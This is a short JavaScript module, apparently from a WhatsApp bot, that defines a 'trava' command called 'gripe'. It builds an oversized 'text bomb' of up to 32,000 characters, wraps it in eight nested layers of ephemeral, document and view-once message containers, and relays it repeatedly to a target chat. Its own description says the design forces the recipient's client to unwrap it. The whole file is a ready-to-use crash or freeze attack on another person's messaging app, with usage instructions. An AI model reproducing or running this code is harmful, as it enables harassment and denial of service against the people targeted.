import { PREFIX } from "../../../config.js";
import { executarTrava, novoId, bombaVariada, numero } from "../../../utils/travaLib.js";

const mod = {
  slug: "gripe",
  nome: "gripe",
  async run(sock, jid, opts = {}) {
    const n = Math.min(numero(opts, "n", 20000), 32000);
    const voltas = Math.min(numero(opts, "voltas", 3), 6);

    for (let v = 0; v < voltas; v++) {
      let interno = { extendedTextMessage: { text: bombaVariada(n) } };

      for (let i = 0; i < 8; i++) {
        interno = {
          ephemeralMessage: {
            message: { documentWithCaptionMessage: { message: { viewOnceMessageV2: { message: interno } } } },
          },
        };
      }

      await sock.relayMessage(jid, interno, { messageId: novoId() });
    }
  },
};

export default {
  name: "gripe",
  description: "Texto bomba aninhado em camadas de wrappers para forçar desembrulho.",
  commands: ["gripe", "trava-gripe"],
  usage: `${PREFIX}trava gripe --n 20000 --voltas 3`,
  handle: (ctx) => executarTrava(ctx, mod),
};